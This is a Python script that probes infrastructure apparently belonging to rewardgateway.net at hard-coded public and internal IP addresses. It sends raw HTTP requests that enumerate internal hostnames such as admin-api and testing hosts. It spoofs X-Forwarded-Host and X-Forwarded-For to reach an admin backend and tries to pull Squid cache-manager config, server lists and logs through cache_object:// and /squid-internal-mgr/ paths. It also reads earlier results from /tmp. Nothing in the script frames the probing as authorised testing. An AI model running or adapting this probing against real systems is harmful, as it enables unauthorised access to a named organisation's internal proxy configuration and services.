import socket, time, json
from concurrent.futures import ThreadPoolExecutor

def raw(ip, port, payload, timeout=4, cap=6000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        st = ls[0].decode('latin1', 'replace') if ls else ''
        hd = {}
        for l in ls[1:25]:
            ll = l.decode('latin1', 'replace')
            if ':' in ll:
                k, v = ll.split(':', 1)
                hd[k.strip().lower()] = v.strip()
        return st, hd, b
    except Exception as e:
        return 'ERR ' + repr(e)[:40], {}, b''

def geth(ip, host, path='/', extra=''):
    return ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n%sConnection: close\r\n\r\n' % (path, host, extra)).encode()

def brief(r):
    st, hd, b = r
    return '%s|xsq=%s|len=%d|B=%r' % (st[:22], (hd.get('x-squid-error') or '')[:18], len(b), b[:40])

print('== TIME per IP ==', flush=True)
for ip in ['3.33.252.102', '15.197.228.68', '52.223.15.82', '3.33.145.221']:
    t = time.time()
    r = raw(ip, 80, geth(ip, 'api.rewardgateway.net'), timeout=4)
    print('T', ip, round(time.time() - t, 1), brief(r)[:70], flush=True)

print('== D2 3.33.145.221 remaining hosts ==', flush=True)
H2 = ['retailmeta.rewardgateway.net', 'api.testing.aws.rewardgateway.net',
      'inbound.production.aws.rewardgateway.net', 'admin-api.rewardgateway.net']
def one(h):
    return h, raw('3.33.145.221', 80, geth('3.33.145.221', h), timeout=4)
with ThreadPoolExecutor(max_workers=4) as ex:
    for h, r in ex.map(one, H2):
        print('D2', h, brief(r)[:80], flush=True)

print('== E variants ==', flush=True)
VAR = [('http10_nohost', 'GET / HTTP/1.0\r\nConnection: close\r\n\r\n'),
       ('http11_nohost', 'GET / HTTP/1.1\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n'),
       ('xhf_admin', 'GET / HTTP/1.1\r\nHost: api.rewardgateway.net\r\nX-Forwarded-Host: admin-api.rewardgateway.net\r\nX-Forwarded-For: 127.0.0.1\r\nConnection: close\r\n\r\n'),
       ('options', 'OPTIONS / HTTP/1.1\r\nHost: api.rewardgateway.net\r\nConnection: close\r\n\r\n')]
for n, pl in VAR:
    r = raw('3.33.252.102', 80, pl.encode(), timeout=4)
    print('E', n, brief(r)[:90], flush=True)

print('== F transparent squid mgr ==', flush=True)
F = [('p_info_h_ip', geth('3.33.252.102', '3.33.252.102', '/squid-internal-mgr/info')),
     ('p_info_h_api', geth('3.33.252.102', 'api.rewardgateway.net', '/squid-internal-mgr/info')),
     ('p_info_h_local', geth('3.33.252.102', 'localhost', '/squid-internal-mgr/info')),
     ('p_conf_h_local', geth('3.33.252.102', 'localhost', '/squid-internal-mgr/config')),
     ('co_info', b'GET cache_object://localhost/info HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n'),
     ('co_conf', b'GET cache_object://localhost/config HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n')]
for n, pl in F:
    r = raw('3.33.252.102', 80, pl, timeout=4)
    print('F', n, brief(r)[:150], flush=True)

print('== G NLB mgr config ==', flush=True)
G = [('co_conf', 'GET cache_object://localhost/config HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nConnection: close\r\n\r\n'),
     ('path_conf', 'GET /squid-internal-mgr/config HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: curl/7.88\r\nConnection: close\r\n\r\n'),
     ('co_srvs', 'GET cache_object://localhost/server_list HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nConnection: close\r\n\r\n')]
def g_one(t):
    ip, n, tmpl = t
    return ip, n, raw(ip, 80, tmpl.replace('{ip}', ip).encode(), timeout=4)
gt = [(ip, n, t) for ip in ['10.31.169.148', '10.31.221.97', '10.31.242.36'] for n, t in G]
with ThreadPoolExecutor(max_workers=9) as ex:
    for ip, n, r in ex.map(g_one, gt):
        print('G', ip, n, brief(r)[:100], flush=True)

print('== H cached ==', flush=True)
try:
    d = json.load(open('/tmp/i26167_sq3.json'))
    P = d.get('P', d)
    for k in ['mgr_config', 'mgr_server_list', 'mgr_peer_select', 'mgr_log']:
        e = P.get(k)
        if e:
            t = (e.get('txt', '') or '').replace('\r', '').replace('\n', ' | ')
            print('H', k, e.get('len'), t[:260], flush=True)
    tt = open('/tmp/i26167_sq3.json', 'rb').read().decode('latin1')
    print('H cache_peer?', 'cache_peer' in tt, 'http_access?', 'http_access' in tt, flush=True)
except Exception as e:
    print('H err', repr(e)[:60], flush=True)
try:
    for fn in ['i26167_sq2.json', 'i26167_sq5.json']:
        tt = open('/tmp/' + fn, 'rb').read().decode('latin1')
        print('H', fn, 'cache_peer', 'cache_peer' in tt, 'http_access', 'http_access' in tt, 'len', len(tt), flush=True)
except Exception as e:
    print('H err2', repr(e)[:60], flush=True)
print('END', flush=True)
